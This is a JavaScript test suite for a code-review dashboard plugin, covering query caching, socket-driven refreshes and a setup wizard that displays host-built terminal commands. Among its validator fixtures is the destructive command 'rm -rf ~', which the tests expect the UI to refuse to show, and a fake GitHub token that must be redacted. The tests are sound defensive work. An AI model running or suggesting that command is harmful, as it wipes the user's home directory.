      await a.buttons([region]).find(button => button.props.children === 'Retry').props.onClick()
      await settle(client)
      assert.equal(calls().length, before + 1)
      assert.equal(a.calls.at(-1), '/health?loop=other-loop&probe=1')
      assert.equal(a.healthResult().isError, false)
      assert.doesNotMatch(a.text(a.tree()), /Health: showing last good data/)
    } finally { a.dispose(); b.dispose(); client.clear() }
  })

  for (const [failure, reason] of [[new Error('403: {}'), 'caller'], [new Error('private transport'), 'unreachable']]) {
    test('health real TanStack fallback dedupes concurrent observers and remount; manual refresh recovers: ' + reason, async () => {
      const client = new QueryClient({ defaultOptions: { queries: { gcTime: Infinity } } })
      const h = await harness({ queryClient: client }); const cleanups = []
      try {
        h.render('page'); const opts = h.options.health
        h.respond({ ...healthFixture(), offline: true }); h.readFails('&probe=1', failure)
        const a = new QueryObserver(client, opts), b = new QueryObserver(client, opts)
        cleanups.push(a.subscribe(() => {}), b.subscribe(() => {})); await settle(client)
        assert.equal(h.calls.length, 2, 'one probe plus one offline read across concurrent observers')
        assert.equal(a.getCurrentResult().data.probeFailure, reason)
        cleanups.splice(0).forEach(fn => fn())
        const remount = new QueryObserver(client, opts)
        cleanups.push(remount.subscribe(() => {})); await settle(client)
        h.sockets[0].callback(invalidation()); await settle(client)
        assert.equal(h.calls.length, 2, 'fresh remount and socket do not repeat either read')
        h.queries.health = remount.getCurrentResult(); h.render('page')
        h.respond(healthFixture())
        await h.buttons(h.tree()).find(b => b.props.children === 'Refresh GitHub').props.onClick()
        await settle(client)
        assert.equal(h.calls.length, 3); assert.equal(h.calls.at(-1), '/health?loop=fixture-loop&probe=1')
        assert.equal(remount.getCurrentResult().data.offline, false)
        assert.equal(remount.getCurrentResult().data.probeFailure, null)
        h.readFails('/health'); await remount.refetch()
        assert.equal(h.calls.length, 5, 'both failed reads are bounded')
        h.queries.health = remount.getCurrentResult(); h.render('page')
        assert.match(h.text(h.tree()), /Health: showing last good data, not current status/)
        assert.doesNotMatch(h.text(h.tree()), /private transport/)
      } finally { cleanups.forEach(fn => fn()); h.dispose(); client.clear() }
    })
  }

  test('health real TanStack: automatic observers dedupe, switch loop, preserve freshness and recover manually', async () => {
    const client = new QueryClient({ defaultOptions: { queries: { gcTime: Infinity } } })
    const h = await harness({ queryClient: client })
    const cleanups = []
    try {
      h.render('page'); h.respond(healthFixture())
      const opts = h.options.health
      const a = new QueryObserver(client, opts), b = new QueryObserver(client, opts)
      cleanups.push(a.subscribe(() => {}), b.subscribe(() => {}))
      await settle(client)
      assert.equal(h.calls.filter(c => typeof c === 'string').length, 1)
      assert.equal(h.calls[0], '/health?loop=fixture-loop&probe=1')
      assert.equal(a.getCurrentResult().data, b.getCurrentResult().data)
      const fresh = new QueryObserver(client, opts)
      cleanups.push(fresh.subscribe(() => {})); await settle(client)
      assert.equal(h.calls.length, 1, 'fresh mount shares result')
      h.sockets[0].callback(invalidation()); await settle(client)
      assert.equal(h.calls.length, 1, 'local socket never repeats doctor')
      h.queries.loops = h.good({ loops: [{ id: 'fixture-loop' }, { id: 'other-loop' }] })
      h.render('page'); h.buttons(h.tree()).find(b => b.props.children === 'other-loop').props.onClick()
      const other = h.options.health
      assert.equal(other.queryKey[2], 'other-loop')
      h.respond(healthFixture('other-loop'))
      const switched = new QueryObserver(client, other)
      cleanups.push(switched.subscribe(() => {})); await settle(client)
      assert.equal(h.calls.at(-1), '/health?loop=other-loop&probe=1')
      h.readFails('/health'); await switched.refetch()
      assert.equal(switched.getCurrentResult().isError, true)
      assert.equal(switched.getCurrentResult().data.loop, 'other-loop', 'last good data retained')
      // A failed read stays on screen as last-good + error; re-rendering the page does not
      // launch another doctor sweep (the mounted observer already owns the query).
      const count = h.calls.filter(c => c === '/health?loop=other-loop&probe=1').length
      h.render('page')
      assert.equal(h.calls.filter(c => c === '/health?loop=other-loop&probe=1').length, count)
      h.queries.health = switched.getCurrentResult(); h.render('page')
      const refresh = h.buttons(h.tree()).find(b => b.props.children === 'Refresh GitHub')
      h.respond(healthFixture('other-loop')); await refresh.props.onClick(); await settle(client)
      assert.equal(h.calls.at(-1), '/health?loop=other-loop&probe=1')
      assert.equal(switched.getCurrentResult().isError, false)
    } finally { cleanups.forEach(fn => fn()); h.dispose(); client.clear() }
  })

  const LABELS = { health: 'Health', stats: 'Seat turns · 7d', settings: 'Settings', records: 'Local records', hooks: 'Webhook delivery', overview: 'Across all loops' }
  for (const [kind, endpoint] of Object.entries({ health: '/health?loop=fixture-loop&probe=1',
    stats: '/stats?view=turns&since=7d&loop=fixture-loop', settings: '/settings',
    records: '/records?loop=fixture-loop', hooks: '/hooks?loop=fixture-loop', overview: '/overview' })) {
    test('read Retry real REST endpoint: ' + kind, async () => {
      const client = new QueryClient({ defaultOptions: { queries: { retry: false, gcTime: Infinity } } })
      const h = await harness({ queryClient: client }); let unsubscribe
      try {
        // The cross-loop block (and its own QueryStatus) only renders for more than one loop.
        if (kind === 'overview') h.queries.loops = h.good({ loops: [{ id: 'fixture-loop' }, { id: 'other-loop' }] })
        h.render('page'); const opts = h.options[kind]
        h.readFails(endpoint.split('?')[0])
        const observer = new QueryObserver(client, opts)
        unsubscribe = observer.subscribe(() => {}); await settle(client)
        assert.equal(observer.getCurrentResult().isError, true)
        h.queries[kind] = observer.getCurrentResult(); h.render('page')
        // Find THIS query's actual rendered Retry handler by result.refetch identity,
        // not another panel's counter. Its handler invokes the real QueryObserver.
        const result = h.queries[kind]
        // Bind to this read's own QueryStatus sentence and its one Retry button; a shared
        // call counter or another mounted panel's button must not satisfy the assertion.
        const sentence = LABELS[kind] + ': no verified data available.'
        // Smallest region that holds both the sentence and one Retry control.
        const regions = h.flatten(h.tree()).filter(n => typeof n === 'object' &&
          h.text([n]).includes(sentence) &&
          h.buttons([n]).some(b => b.props.children === 'Retry'))
        assert.ok(regions.length >= 1, kind + ' renders its own status region')
        // Pre-order flatten: the deepest matching node is the status row itself, not an ancestor.
        const region = regions.at(-1)
        const retry = h.buttons([region]).filter(b => b.props.children === 'Retry')
        assert.equal(retry.length, 1, kind + ' has exactly one Retry')
        assert.equal(retry[0].props.children, 'Retry')
        const before = h.calls.length
        await retry[0].props.onClick(); await settle(client)
        assert.equal(h.calls.length, before + (kind === 'health' ? 2 : 1))
        assert.equal(h.calls[before], endpoint, 'Retry starts with the selected read, never another panel')
        assert.equal(h.calls.at(-1), kind === 'health' ? '/health?loop=fixture-loop' : endpoint)
        if (kind === 'health') assert.equal(h.calls.filter(c => c === '/health?loop=fixture-loop').length, 2)
        assert.equal(h.calls.filter(c => c === endpoint).length, 2)
        assert.equal(client.getQueryState(opts.queryKey).fetchStatus, 'idle')
      } finally { unsubscribe?.(); h.dispose(); client.clear() }
    })
  }

  test('socket real TanStack: shared page and pane refresh once through REST, reconnect repairs missed changes', async () => {
    const client = new QueryClient({ defaultOptions: { queries: { retry: false, gcTime: Infinity } } })
    const h = await harness({ queryClient: client })
    const subscriptions = []
    try {
      h.render(PANE)
      const pane = h.options.now
      h.render('page')
      const page = h.options.now
      assert.equal(JSON.stringify(page.queryKey), JSON.stringify(pane.queryKey))
      assert.equal(page.staleTime, pane.staleTime)
      assert.equal(page.refetchInterval, pane.refetchInterval)
      h.respond({ ...stalled([]), counts: { pending: 1 } })
      const pageObserver = new QueryObserver(client, page)
      const paneObserver = new QueryObserver(client, pane)
      subscriptions.push(pageObserver.subscribe(() => {}), paneObserver.subscribe(() => {}))
      await settle(client)
      const path = '/now?loop=fixture-loop'
      assert.equal(h.calls.filter(call => call === path).length, 1)
      assert.equal(pageObserver.getCurrentResult().data, paneObserver.getCurrentResult().data)
      const focus = { loop: 'keep-selection' }
      client.setQueryData(['diaktoros', 'focus'], focus)
      client.setQueryData(['other-plugin', 'now'], { keep: true })
      client.setQueryData(['diaktoros', 'pr', 'other-loop', 647], { cached: true })
      const first = pageObserver.getCurrentResult().data
      // Server's initial connection event invalidates an already-fresh mounted query.
      h.respond({ ...stalled([]), counts: { pending: 2 } })
      h.sockets[0].callback(invalidation())
      await settle(client)
      assert.equal(h.calls.filter(call => call === path).length, 2)
      assert.equal(pageObserver.getCurrentResult().data.counts.pending, 2)
      assert.notEqual(pageObserver.getCurrentResult().data, first)
      assert.equal(pageObserver.getCurrentResult().data, paneObserver.getCurrentResult().data)
      assert.equal(client.getQueryData(['diaktoros', 'focus']), focus)
      assert.equal(client.getQueryState(['diaktoros', 'focus']).isInvalidated, false)
      assert.equal(client.getQueryState(['other-plugin', 'now']).isInvalidated, false)
      assert.equal(client.getQueryState(['diaktoros', 'pr', 'other-loop', 647]).isInvalidated, true)
      // SDK reconnect is synthetic here: no messages during downtime; same callback on re-open.
      h.respond({ ...stalled([]), counts: { pending: 3 } })
      assert.equal(pageObserver.getCurrentResult().data.counts.pending, 2)
      h.sockets[0].callback(invalidation())
      await settle(client)
      assert.equal(h.calls.filter(call => call === path).length, 3)
      assert.equal(paneObserver.getCurrentResult().data.counts.pending, 3)
      const freshMount = new QueryObserver(client, pane)
      subscriptions.push(freshMount.subscribe(() => {}))
      await settle(client)
      assert.equal(h.calls.filter(call => call === path).length, 3, 'fresh extra mount does not duplicate reads')
      h.dispose()
      h.sockets[0].callback(invalidation())
      await settle(client)
      assert.equal(h.calls.filter(call => call === path).length, 3)
    } finally {
      subscriptions.forEach(unsubscribe => unsubscribe())
      h.dispose()
      client.clear()
    }
  })

  // #3036: actual REST reads per endpoint, two minutes of a mounted page. "Before" is the handler
  // as it was (every hint refreshed every server view; loops and settings never polled); "after"
  // is the plugin's own socket handler and options. Idle has no hint, a worker burst one every
  // 5 s (the scanner's MIN_GAP), a config edit one hint.
  const BEFORE = ['now', 'overview', 'loops', 'pr', 'stats', 'settings', 'hooks', 'records']
  const reads = async (t, policy, scenario) => {
    const client = new QueryClient({ defaultOptions: { queries: { retry: false, gcTime: Infinity } } })
    const h = await harness({ queryClient: client })
    const unsubscribe = []
    try {
      h.render('page')
      h.respond({})
      for (const kind of ['now', 'overview', 'loops', 'settings', 'hooks', 'stats', 'records']) {
        const opts = policy === 'before' && ['loops', 'settings'].includes(kind)
          ? { ...h.options[kind], refetchInterval: undefined } : h.options[kind]
        unsubscribe.push(new QueryObserver(client, opts).subscribe(() => {}))
      }
      await settle(client)
      const start = h.calls.length
      const hint = () => policy === 'before'
        ? client.invalidateQueries({ queryKey: ['diaktoros'], predicate: q => BEFORE.includes(q.queryKey[1]) })
        : h.sockets[0].callback(invalidation())
      for (let second = 0; second < 120; second += 5) {
        if (scenario === 'burst' || (scenario === 'edit' && second === 0)) hint()
        await settle(client)
        h.advance(5000); t.mock.timers.tick(5000)
        await settle(client)
      }
      const counts = {}
      for (const path of h.calls.slice(start)) {
        const endpoint = String(path).split('?')[0].slice(1)
        counts[endpoint] = (counts[endpoint] || 0) + 1
      }
      return counts
    } finally {
      unsubscribe.forEach(stop => stop())
      h.dispose()
      client.clear()
    }
  }

  test('socket real TanStack: REST reads before and after the hint split for idle, a worker burst and a config edit', async t => {
    t.mock.timers.enable({ apis: ['setInterval'] })
    try {
      const measured = {}
      for (const scenario of ['idle', 'burst', 'edit']) {
        for (const policy of ['before', 'after']) measured[scenario + ' ' + policy] = await reads(t, policy, scenario)
      }
      // Each endpoint over the two minutes. A worker burst no longer forces stats or settings
      // reads; loops still follows every hint (discovery gates the controls). The cost: loops
      // and settings now poll (60 s, 120 s), so a client with no socket still sees config edits.
      const table = (now, overview, loops, settings, hooks, stats, records) =>
        ({ now, overview, loops, settings, hooks, stats, records })
      const expected = {
        'idle before': table(4, 4, 0, 0, 4, 2, 4), 'idle after': table(4, 4, 2, 1, 4, 2, 4),
        'burst before': table(24, 24, 24, 24, 24, 24, 24), 'burst after': table(24, 24, 24, 5, 5, 2, 24),
        'edit before': table(5, 5, 1, 1, 5, 3, 5), 'edit after': table(5, 5, 3, 2, 5, 2, 5)
      }
      for (const [run, counts] of Object.entries(expected)) {
        assert.deepEqual({ ...table(0, 0, 0, 0, 0, 0, 0), ...measured[run] }, counts, run)
      }
      assert.equal(measured['burst after'].stats, measured['idle after'].stats, 'hints add no stats read')
    } finally { t.mock.timers.reset() }
  })

  for (const mode of ['OAuth no-op', 'disconnected']) {
    test(`socket real TanStack: ${mode} retains built-in polling`, async t => {
      t.mock.timers.enable({ apis: ['setInterval'] })
      const client = new QueryClient({ defaultOptions: { queries: { retry: false, gcTime: Infinity } } })
      const h = await harness({ queryClient: client })
      let unsubscribe
      const extra = []
      try {
        h.render(PANE)
        const opts = h.options.now
        assert.equal(opts.refetchInterval, 30000)
        h.respond({ ...stalled([]), counts: { pending: 1 } })
        const observer = new QueryObserver(client, opts)
        unsubscribe = observer.subscribe(() => {})
        await settle(client)
        if (mode === 'disconnected') {
          h.sockets[0].callback(invalidation())
          await settle(client)
        }
        const before = h.calls.length
        h.respond({ ...stalled([]), counts: { pending: 4 } })
        t.mock.timers.tick(30000)
        await settle(client)
        assert.equal(h.calls.length, before + 1)
        assert.equal(observer.getCurrentResult().data.counts.pending, 4)
        assert.equal(h.sockets.length, 1, 'no plugin reconnect or polling transport')
        // #3036: config views read again on their own too, so a loop added or removed and a
        // settings edit show with no socket: loops within 60 s, settings within 120 s.
        h.render('page')
        for (const kind of ['loops', 'settings']) extra.push(new QueryObserver(client, h.options[kind]).subscribe(() => {}))
        await settle(client)
        const read = endpoint => h.calls.filter(call => call === endpoint).length
        const first = { loops: read('/loops'), settings: read('/settings') }
        assert.deepEqual(first, { loops: 1, settings: 1 })
        for (let second = 0; second < 120; second += 30) { t.mock.timers.tick(30000); await settle(client) }
        assert.deepEqual({ loops: read('/loops'), settings: read('/settings') }, { loops: 3, settings: 2 })
      } finally {
        extra.forEach(stop => stop())
        unsubscribe?.()
        h.dispose()
        client.clear()
        t.mock.timers.reset()
      }
    })
  }
}


// --- Set up: the first-run wizard's guide (#2967) -----------------------------------------------

const setupSettle = async () => { for (let i = 0; i < 6; i++) await Promise.resolve() }
const setupInputs = h => h.flatten(h.tree()).filter(n => n.type === 'Input' &&
  ['Repository, or the address of a pull request', 'Pull request', 'Hermes profile the reviewer runs as',
    'Fixer profile'].includes(n.props['aria-label']))
const setupButton = (h, label) => h.buttons(h.tree()).find(b => b.props.children === label)
const setupCode = h => h.flatten(h.tree()).filter(n => n.type === 'code').map(n => n.children.join(''))
const setupCopy = (h, command) => h.flatten(h.tree()).filter(n => n.type === 'div' && n.children.some(c => c.type === 'code' &&
  c.children.join('') === command)).at(-1).children.find(c => c.type === 'Button')

test('setup: the steps are the host\'s, a token is never an input, and kept answers start the boxes', async () => {
  const h = await harness()
  h.queries.setup = h.good(setupFixture({ kept: { repo: 'acme/widgets', pr: '7' } }))
  const text = h.text(h.render('page'))
  assert.match(text, /Check this host Check any time .*See one review Next .*Install a loop that reviews Later .*Add a fixer Later .*Install a loop The other way in/)
  assert.match(text, /This page takes no GitHub token and runs no step/)
  assert.deepEqual(setupInputs(h).map(n => [n.props['aria-label'], n.props.value]),
    [['Repository, or the address of a pull request', 'acme/widgets'], ['Pull request', '7'],
      ['Hermes profile the reviewer runs as', '']])
  assert.match(text, /GitHub token that can read it: asked in the terminal, never here\./)
  assert.equal(h.flatten(h.tree()).filter(n => n.type === 'Input' && /token/i.test(n.props['aria-label'] || '')).length, 0)
  assert.match(text, /Hermes profile the reviewer runs as · optional/)
  // Nothing was asked of the host for rendering: no host check and no command without a click.
  assert.deepEqual(h.calls.filter(c => typeof c === 'string' && c.includes('/setup')), [])
  assert.equal(h.setupCalls.length, 0)
})

test('setup: the command is the host\'s answer to exactly the typed answers, and a problem shows no command', async () => {
  const h = await harness()
  h.render('page')
  const type = (label, value) => setupInputs(h).find(n => n.props['aria-label'] === label).props.onChange({ target: { value } })
  type('Repository, or the address of a pull request', '  https://github.com/acme/widgets/pull/7  ')
  type('Hermes profile the reviewer runs as', '   ')
  const terminal = [{ question: 'GitHub token that can read it', why: 'w' }]
  h.respond({ step: 'try', problems: {}, profiles: {}, command: 'hermes dk start --repo=acme/widgets --pr=7', terminal })
  setupButton(h, 'Show the command').props.onClick()
  assert.equal(setupButton(h, 'Checking…').props.disabled, true)
  await setupSettle()
  // Blank boxes are left out, typed ones are trimmed, and nothing else is sent.
  assert.equal(JSON.stringify(h.setupCalls), JSON.stringify([{ method: 'POST', body: { step: 'try',
    answers: { repo: 'https://github.com/acme/widgets/pull/7' } } }]))
  assert.deepEqual(setupCode(h), ['hermes dk start --repo=acme/widgets --pr=7'])
  assert.match(h.text(h.tree()), /Run this in a terminal\. It asks for anything left out, and for: GitHub token that can read it\./)
  // Typing again takes the shown command away: it no longer answers what is in the boxes.
  type('Pull request', 'seven')
  assert.deepEqual(setupCode(h), [])
  h.respond({ step: 'try', problems: { pr: 'a pull request is its number' }, profiles: {}, command: '', terminal })
  setupButton(h, 'Show the command').props.onClick()
  await setupSettle()
  assert.match(h.text(h.tree()), /a pull request is its number/)
  assert.deepEqual(setupCode(h), [])
  assert.equal(JSON.stringify(h.setupCalls[1].body.answers),
    JSON.stringify({ repo: 'https://github.com/acme/widgets/pull/7', pr: 'seven' }))
})

test('setup: an answer that cannot be verified, or a failed request, shows no command', async () => {
  const good = { step: 'try', problems: {}, profiles: {}, command: 'hermes dk start --repo=a/b', terminal: [] }
  const bad = [{ ...good, problems: { repo: 'wrong' } }, { ...good, command: 'rm -rf ~' }, { ...good, command: '' },
    { ...good, step: 'fix' }, { ...good, problems: { token: 'x' }, command: '' }, { ...good, terminal: [{}] },
    { ...good, problems: { repo: '' }, command: '' }, null, [], { ...good, profiles: undefined },
    { ...good, profiles: { reviewer_profile: { name: 'r', valid: true, exists: false, commands: ['rm -rf ~'] } } },
    { ...good, profiles: { reviewer_profile: { name: 'r', valid: true, exists: false, commands: [] } } },
    { ...good, profiles: { reviewer_profile: { name: 'r', valid: true, exists: true, commands: ['hermes -p r model'] } } },
    { ...good, profiles: { reviewer_profile: { name: 'R!', valid: false, exists: true, commands: [] } } },
    { ...good, profiles: { token: { name: 'r', valid: true, exists: true, commands: [] } } }]
  for (const answer of bad) {
    const h = await harness()
    h.render('page')
    h.respond(answer)
    setupButton(h, 'Show the command').props.onClick()
    await setupSettle()
    assert.match(h.text(h.tree()), /Command not built\. Backend response could not be verified\./, JSON.stringify(answer))
    assert.deepEqual(setupCode(h), [])
  }
  // Defense in depth: a token the host let through in a command is not shown.
  const leaky = await harness()
  leaky.render('page')
  leaky.respond({ ...good, command: 'hermes dk start --reviewer-profile=ghp_THESECRETVALUE0123456789' })
  setupButton(leaky, 'Show the command').props.onClick()
  await setupSettle()
  assert.deepEqual(setupCode(leaky), ['hermes dk start --reviewer-profile=[redacted]'])
  const h = await harness()
  h.render('page')
  h.readFails('/setup/command', new Error('400: {"detail":"ghp_THESECRETVALUE0123456789 /home/private"}'))
  setupButton(h, 'Show the command').props.onClick()
  await setupSettle()
  assert.match(h.text(h.tree()), /Command not built\. Backend read failed\./)
  assert.doesNotMatch(h.text(h.tree()), /THESECRET|\/home\/private/)
})

test('setup: the host check is read on a click, with each missing thing and its fix', async () => {
  const h = await harness()
  h.render('page')
  h.respond({ ready: true, missing: [], runtimes: ['needed: Rust at /r', '– Go: none ghp_THESECRETVALUE0123456789'] })
  setupButton(h, 'Check this host').props.onClick()
  assert.equal(setupButton(h, 'Checking…').props.disabled, true)
  await setupSettle()
  assert.deepEqual(h.calls.filter(c => c === '/setup/preflight'), ['/setup/preflight'])
  let text = h.text(h.tree())
  assert.match(text, /This host can run a sandboxed turn\. needed: Rust at \/r – Go: none \[redacted\]/)
  assert.doesNotMatch(text, /THESECRET/)
  h.respond({ ready: false, runtimes: [], missing: [{ name: 'bwrap', detail: 'not on PATH', fix: 'apt install bubblewrap' }] })
  setupButton(h, 'Check this host').props.onClick()
  await setupSettle()
  text = h.text(h.tree())
  assert.match(text, /cannot run a sandboxed turn yet\. Missing: bwrap: not on PATH Fix: apt install bubblewrap/)
  assert.doesNotMatch(text, /This host can run a sandboxed turn\./)
  for (const answer of [{ ready: true, runtimes: [], missing: [{ name: 'x', detail: '', fix: '' }] },
    { ready: false, runtimes: [], missing: [] }, { ready: true, missing: [] }, { ready: 'yes', runtimes: [], missing: [] }]) {
    h.respond(answer)
    setupButton(h, 'Check this host').props.onClick()
    await setupSettle()
    assert.match(h.text(h.tree()), /Host check not read\. Backend response could not be verified\./, JSON.stringify(answer))
    assert.doesNotMatch(h.text(h.tree()), /can run a sandboxed turn\.|Missing:/)
  }
  setupButton(h, 'Check again').props.onClick()
  assert.equal(h.calls.at(-1), 'refetch')
})

test('setup: a loop that only reviews carries the command that reaches it, and no boxes once a loop is here', async () => {
  const h = await harness()
  const loops = [{ id: 'w', repo: 'acme/widgets', fixer: false, fixer_way: 'start', fixer_command: 'hermes dk start --repo=acme/widgets' },
    { id: 'h', repo: 'acme/hooked', fixer: false, fixer_way: 'sweep', fixer_command: 'hermes dk set --loop=h --ingress=sweep' },
    { id: 'd', repo: 'acme/double', fixer: false, fixer_way: 'setup', fixer_command: 'hermes dk setup --add-fixer --id=d' },
    { id: 'g', repo: 'acme/gadgets', fixer: true, fixer_way: '', fixer_command: '' }]
  h.queries.setup = h.good(setupFixture({ next: 'fix', loops }))
  const text = h.text(h.render('page'))
  assert.match(text, /See one review Done .*Install a loop that reviews Done .*Add a fixer Next/)
  assert.deepEqual(setupCode(h), ['hermes dk start --repo=acme/widgets', 'hermes dk set --loop=h --ingress=sweep',
    'hermes dk setup --add-fixer --id=d'])
  assert.match(text, /w · acme\/widgets: This loop only reviews\. To give it a fixer, run in a terminal:/)
  assert.match(text, /h · acme\/hooked: This loop only reviews, and a fixer can be added only to a loop on the sweep\./)
  assert.match(text, /d · acme\/double: This loop only reviews, and the wizard cannot tell it from another loop/)
  assert.doesNotMatch(text, /acme\/gadgets:/)
  assert.deepEqual(setupInputs(h), [])
  assert.equal(setupButton(h, 'Show the command'), undefined)
  h.queries.setup = h.good(setupFixture({ next: '', loops: loops.slice(1) }))
  assert.match(h.text(h.render('page')), /Add a fixer Not from here/)
})

test('setup: a loop with a fixer is told what it can still have, with the wizard\u2019s own command or none', async () => {
  // #3378 part 4: the finish step. Which parts a loop lacks and how it is reached are the host's.
  const h = await harness()
  const fixed = { fixer: true, fixer_way: '', fixer_command: '' }
  const loops = [
    { id: 'g', repo: 'acme/gadgets', ...fixed, finish_lacks: ['adjudicator', 'triage'], finish_way: 'start', finish_command: 'hermes dk start --repo=acme/gadgets' },
    { id: 't', repo: 'acme/tools', ...fixed, finish_lacks: ['triage'], finish_way: 'start', finish_command: 'hermes dk start --repo=acme/tools' },
    { id: 'd', repo: 'acme/double', ...fixed, finish_lacks: ['adjudicator'], finish_way: 'hand', finish_command: '' },
    { id: 'n', repo: 'acme/no', ...fixed, finish_lacks: ['adjudicator', 'triage'], finish_declined: ['adjudicator', 'triage'], finish_way: 'declined', finish_command: '' },
    { id: 'w', repo: 'acme/whole', ...fixed }]
  h.queries.setup = h.good(setupFixture({ next: 'finish', loops }))
  const text = h.text(h.render('page'))
  assert.match(text, /Add a fixer Done .*Finish the loop Next/)
  assert.deepEqual(setupCode(h), ['hermes dk start --repo=acme/gadgets', 'hermes dk start --repo=acme/tools'])
  assert.match(text, /g · acme\/gadgets: This loop can also have an adjudicator and labels on new issues\. To be asked about it, run in a terminal:/)
  assert.match(text, /t · acme\/tools: This loop can also have labels on new issues\. To be asked/)
  assert.doesNotMatch(text, /does not ask about that/)      // nothing was told no for these
  assert.match(text, /d · acme\/double: This loop can also have an adjudicator\. The wizard cannot tell this loop from another loop of its repository/)
  assert.doesNotMatch(text, /acme\/no:|acme\/whole:/)       // told no, or whole: no line with a bare command
  h.queries.setup = h.good(setupFixture({ next: '', loops: loops.slice(3), finish: 'declined' }))
  assert.match(h.text(h.render('page')), /Finish the loop Declined/)
  assert.deepEqual(setupCode(h), [])
})

// The finish step's boxes (#3378 part 4b).
// Every box of the Set up section, the first review's too, by its label (the page has other inputs).
const SETUP_BOXES = ['Repository, or the address of a pull request', 'Pull request', 'Hermes profile the reviewer runs as',
  'Hermes profile the adjudicator runs as', 'Hermes profile that reads new issues', 'GitHub logins whose new issues get labels', 'Labels it may apply']
const finishNodes = h => h.flatten(h.tree()).filter(n => n.type === 'Input' && SETUP_BOXES.includes(n.props['aria-label']))
const finishInputs = h => finishNodes(h).map(n => n.props['aria-label'])
const finishPicker = h => h.flatten(h.tree()).find(n => n.type === 'select' && n.props['aria-label'] === 'Loop to finish')
const finishLoops = () => {
  const fixed = { fixer: true, fixer_way: '', fixer_command: '' }
  return [
    { id: 'g', repo: 'acme/gadgets', ...fixed, finish_lacks: ['adjudicator', 'triage'], finish_way: 'start', finish_command: 'hermes dk start --repo=acme/gadgets' },
    { id: 't', repo: 'acme/tools', ...fixed, finish_lacks: ['triage'], finish_way: 'start', finish_command: 'hermes dk start --repo=acme/tools' },
    { id: 'd', repo: 'acme/double', ...fixed, finish_lacks: ['adjudicator'], finish_way: 'hand', finish_command: '' },
    { id: 'n', repo: 'acme/no', ...fixed, finish_lacks: ['adjudicator', 'triage'], finish_declined: ['adjudicator', 'triage'], finish_way: 'declined', finish_command: '' },
    { id: 'w', repo: 'acme/whole', ...fixed }]
}
const ADJ = 'Hermes profile the adjudicator runs as'
const TRIAGE_BOXES = ['Hermes profile that reads new issues', 'GitHub logins whose new issues get labels', 'Labels it may apply']

test('setup: the finish step has boxes for exactly what the chosen loop lacks, and the command is the host\u2019s for that loop', async () => {
  const h = await harness()
  h.queries.setup = h.good(setupFixture({ next: 'finish', loops: finishLoops() }))
  let text = h.text(h.render('page'))
  assert.match(text, /Finish the loop: g · acme\/gadgets/)
  assert.deepEqual(finishInputs(h), [ADJ, ...TRIAGE_BOXES])
  // #3475: the step asks for no token, the command can: declined, it goes on to one review.
  const after = /If you say no to everything it offers, the wizard asks before it goes on to one review, which needs a GitHub token and a pull request; a no there ends it with nothing changed\./
  assert.match(text, /Every box is optional: the terminal asks for what is left out, and before it changes the loop\. This step asks for no token\. If you say no to everything/)
  assert.match(text, after)
  assert.doesNotMatch(text, /It asks for no token\./)
  assert.doesNotMatch(text, /asked in the terminal, never here|You said no/)
  // The loops the terminal can reach, one told no among them; not the one it cannot, nor the whole one.
  assert.deepEqual(finishPicker(h).children.map(option => option.props.value), ['g', 't', 'n'])
  const type = (label, value) => h.flatten(h.tree()).find(n => n.type === 'Input' && n.props['aria-label'] === label).props.onChange({ target: { value } })
  type(ADJ, '  arbiter ')
  type('Labels it may apply', 'bug, good first issue')
  const command = 'hermes dk start --repo=acme/gadgets --adjudicator-profile=arbiter --triage-labels=\'bug, good first issue\''
  h.respond({ step: 'finish', loop: 'g', problems: {}, command, terminal: [],
    profiles: { adjudicator_profile: { name: 'arbiter', valid: true, exists: true, commands: [] } } })
  setupButton(h, 'Show the command').props.onClick()
  await setupSettle()
  // The loop goes beside the answers; its repository is never typed, and nothing else is sent.
  assert.equal(JSON.stringify(h.setupCalls), JSON.stringify([{ method: 'POST', body: { step: 'finish',
    answers: { adjudicator_profile: 'arbiter', triage_labels: 'bug, good first issue' }, loop: 'g' } }]))
  text = h.text(h.tree())
  assert.ok(setupCode(h).includes(command))
  assert.match(text, /Run this in a terminal\. It asks for anything left out, and before it changes the loop\. If you say no to everything it offers, the wizard asks before it goes on to one review, which needs a GitHub token/)
  assert.doesNotMatch(text, /nothing more/)
  assert.match(text, /Hermes has a profile named arbiter\./)
  // A list box takes more than one answer's 200 characters; a profile box its own bound.
  const max = label => h.flatten(h.tree()).find(n => n.type === 'Input' && n.props['aria-label'] === label).props.maxLength
  assert.deepEqual([max(ADJ), max('Labels it may apply'), max('GitHub logins whose new issues get labels')], [255, 2000, 2000])
  // Another loop is another question: its own boxes, empty, and the shown command is gone.
  finishPicker(h).props.onChange({ target: { value: 't' } })
  text = h.text(h.tree())
  assert.match(text, /Finish the loop: t · acme\/tools/)
  assert.deepEqual(finishInputs(h), TRIAGE_BOXES)
  assert.deepEqual(finishNodes(h).map(n => n.props.value), ['', '', ''])
  assert.ok(!setupCode(h).includes(command))
})

test('setup: a loop told no is said to be, and a profile named in its box is what asks again', async () => {
  const h = await harness()
  h.queries.setup = h.good(setupFixture({ next: '', finish: 'declined', loops: finishLoops().slice(3) }))
  let text = h.text(h.render('page'))
  assert.match(text, /Finish the loop Declined/)
  assert.match(text, /Finish the loop: n · acme\/no/)
  assert.equal(finishPicker(h), undefined, 'one loop: nothing to choose')
  assert.match(text, /You said no to an adjudicator and labels on new issues for this loop, so the wizard does not ask about it again by itself\. Name its profile here and the command will ask\./)
  // With nothing named the host gives no command, and says why in the box.
  h.respond({ step: 'finish', loop: 'n', problems: { adjudicator_profile: 'you said no to this for this loop' }, profiles: {}, command: '', terminal: [] })
  setupButton(h, 'Show the command').props.onClick()
  await setupSettle()
  assert.equal(JSON.stringify(h.setupCalls[0].body), JSON.stringify({ step: 'finish', answers: {}, loop: 'n' }))
  assert.match(h.text(h.tree()), /you said no to this for this loop/)
  assert.deepEqual(setupCode(h), [])
  // A profile Hermes lacks is offered to be made here, as in the reviewer's box (#3372).
  h.flatten(h.tree()).find(n => n.type === 'Input' && n.props['aria-label'] === ADJ).props.onChange({ target: { value: 'arbiter' } })
  const made = ['hermes -p default profile create arbiter --clone']
  h.respond({ step: 'finish', loop: 'n', problems: {}, terminal: [], command: 'hermes dk start --repo=acme/no --adjudicator-profile=arbiter',
    profiles: { adjudicator_profile: { name: 'arbiter', valid: true, exists: false, commands: made } } })
  setupButton(h, 'Show the command').props.onClick()
  await setupSettle()
  text = h.text(h.tree())
  assert.match(text, /Hermes has no profile named arbiter yet\./)
  assert.ok(setupButton(h, 'Make it here'))
  assert.deepEqual(setupCode(h), [...made, 'hermes dk start --repo=acme/no --adjudicator-profile=arbiter'])
})

